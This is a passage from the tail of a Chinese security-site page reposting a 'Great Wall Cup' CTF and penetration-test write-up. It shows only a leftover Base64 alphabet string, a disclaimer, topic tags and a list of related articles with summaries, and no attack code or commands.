3wFSz1/uDPQTnfqasBrW6VmdkX9GIK7vx5HMUOCEZoLh+iRYN0gbApJ48etcl2yj
“`

验证的方式是通过这个图片是否揭秘成功

![image](https://mmbiz.qpic.cn/sz_mmbiz_png/L5p13fmOxK23XhSHD6iaKvF3XbUuEs65iaww7aS0FQucHIx5jAjPbQtms0bTiarVZic1nNqNChp7FwFuQFs0gqqMyIvmFQdIfyjfy1XWSlDat8Q/640?wx_fmt=png&from=appmsg&watermark=1)

---

**免责声明：**

> 本文所载程序、技术方法仅面向合法合规的安全研究与教学场景，旨在提升网络安全防护能力，具有明确的技术研究属性。
>
> 任何单位或个人未经授权，将本文内容用于攻击、破坏等非法用途的，由此引发的全部法律责任、民事赔偿及连带责任，均由行为人独立承担，本站不承担任何连带责任。
>
> 本站内容均为技术交流与知识分享目的发布，若存在版权侵权或其他异议，请通过邮件联系处理，具体联系方式可点击页面上方的**联系我**。

本文转载自：Zer0day安全 李七庄驾校
李七庄驾校《第三届”长城杯”网数智安全大赛CTF&渗透WP全流程》

登录收藏https://zone.ci//secarticles/wx/529136.html
复制链接
复制链接

![weixin](/zone_ci_images/copyright.png)

### 版权声明

本站仅做备份收录，仅供研究与教学参考之用。
读者将信息用于其他用途的，全部法律及连带责任由读者自行承担，本站不承担任何责任。

[ZONE.CI 全球网 | 安全领域涉猎者-乌云独行地带](//security.zone.ci/ "ZONE.CI 全球网 | 安全领域涉猎者-乌云独行地带")

[*ZONE.CI 全球网*](//security.zone.ci/ "ZONE.CI 全球网")

[安全领域涉猎者-乌云独行地带](//security.zone.ci/ "安全领域涉猎者-乌云独行地带")

- [java反序列化](/e/tags/?tagname=java反序列化 "java反序列化")
- [文件上传](/e/tags/?tagname=文件上传 "文件上传")
- [springgatewayrce](/e/tags/?tagname=springgatewayrce "springgatewayrce")
- [二进制逆向](/e/tags/?tagname=二进制逆向 "二进制逆向")
- [suid提权](/e/tags/?tagname=suid提权 "suid提权")
- [双网卡](/e/tags/?tagname=双网卡 "双网卡")
- [目录遍历](/e/tags/?tagname=目录遍历 "目录遍历")

[![自动化侦察reconFTW]()](/secarticles/wx/529135.html)

## [自动化侦察reconFTW](/secarticles/wx/529135.html)

[![第三届”长城杯”网数智安全大赛CTF&渗透WP全流程]()](/secarticles/wx/529136.html)

## [第三届”长城杯”网数智安全大赛CTF&渗透WP全流程](/secarticles/wx/529136.html)

[![数学题库相似题检索系统]()](/secarticles/wx/529133.html)

## [数学题库相似题检索系统](/secarticles/wx/529133.html)

[![AI开发者必备：4款内网穿透工具，让本地大模型服务秒变公网API]()](/secarticles/wx/529134.html)

## [AI开发者必备：4款内网穿透工具，让本地大模型服务秒变公网API](/secarticles/wx/529134.html)

[![（57）风险评估的策划和实施—企业信息安全负责人必读系列丛书书稿《ISO/IEC42001:2023人工智能管理体系的标准谬误辨析与实施详解》]()](/secarticles/wx/529132.html)

## [（57）风险评估的策划和实施—企业信息安全负责人必读系列丛书书稿《ISO/IEC42001:2023人工智能管理体系的标准谬误辨析与实施详解》](/secarticles/wx/529132.html)

[![Agent记忆缝合怪fusion-memory]()](/secarticles/wx/529129.html)

## [Agent记忆缝合怪fusion-memory](/secarticles/wx/529129.html)

[![孚盟云CRMBusinessPriceListList.aspxSQL注入漏洞]()](/secarticles/wx/529130.html)

## [孚盟云CRMBusinessPriceListList.aspxSQL注入漏洞](/secarticles/wx/529130.html)

[![RFC813之Deepseek总结版]()](/secarticles/wx/529131.html)

## [RFC813之Deepseek总结版](/secarticles/wx/529131.html)

[![（59）内部审核—企业信息安全负责人必读系列丛书书稿《ISO/IEC42001:2023人工智能管理体系的标准谬误辨析与实施详解》]()](/secarticles/wx/529128.html)

## [（59）内部审核—企业信息安全负责人必读系列丛书书稿《ISO/IEC42001:2023人工智能管理体系的标准谬误辨析与实施详解》](/secarticles/wx/529128.html)

[![社区[bl0ckdev]打造一个人的本地进攻性红队小组agent的碰壁之路[1]]()](/secarticles/wx/529126.html)

## [社区[bl0ckdev]打造一个人的本地进攻性红队小组agent的碰壁之路[1]](/secarticles/wx/529126.html)

[![自动化侦察reconFTW](/images/random/titlepic/5.jpg)](/secarticles/wx/529135.html)
[网络安全文章](/secarticles/wx/)


文章总结： reconFTW是一款专为渗透测试人员设计的自动化侦察工具，集成子域名枚举、漏洞扫描、开源情报收集等功能，支持分布式扫描和自定义工作流，可有效提升目

 05-060
[评论](#respond)

[![第三届”长城杯”网数智安全大赛CTF&渗透WP全流程](/images/random/titlepic/5.jpg)](/secarticles/wx/529136.html)
[网络安全文章](/secarticles/wx/)


文章总结： 本文详细记录了第三届’长城杯’网络安全大赛CTF与渗透测试全流程，涵盖从外网渗透到内网横向移动的完整攻击链。关键发现包括通过目录遍历获取数据库凭证、

 05-060
[评论](#respond)

![（53）人工智能目标的确定—企业信息安全负责人必读系列丛书书稿《ISO/IEC42001:2023人工智能管理体系的标准谬误辨析与实施详解》](/images/random/titlepic/3.jpg)
[网络安全文章](/secarticles/wx/)


文章总结： 本文是ISO/IEC42001人工智能管理体系实施指南的一部分，重点阐述了组织在人工智能目标设定上的两个关键层面：组织层面的总目标和部门层面的分解目

 05-060
[评论](#respond)

[![数学题库相似题检索系统](/images/random/titlepic/8.jpg)](/secarticles/wx/529133.html)
[网络安全文章](/secarticles/wx/)


文章总结： 本文设计并实现了一个面向大规模数学题库的公式增强型相似题检索系统，通过LaTeX公式规范化、语义向量召回与规则重排的混合检索框架，实现对原题、改写题

 05-060
[评论](#respond)

[ZONE.CI 全球网 | 安全领域涉猎者-乌云独行地带](//security.zone.ci/ "安全领域涉猎者-乌云独行地带")

[*安全领域涉猎者-乌云独行地带*](//security.zone.ci/ "安全领域涉猎者-乌云独行地带")

[ZONE.CI 全球网](//security.zone.ci/ "安全领域涉猎者-乌云独行地带")

评论：0   参与：  0

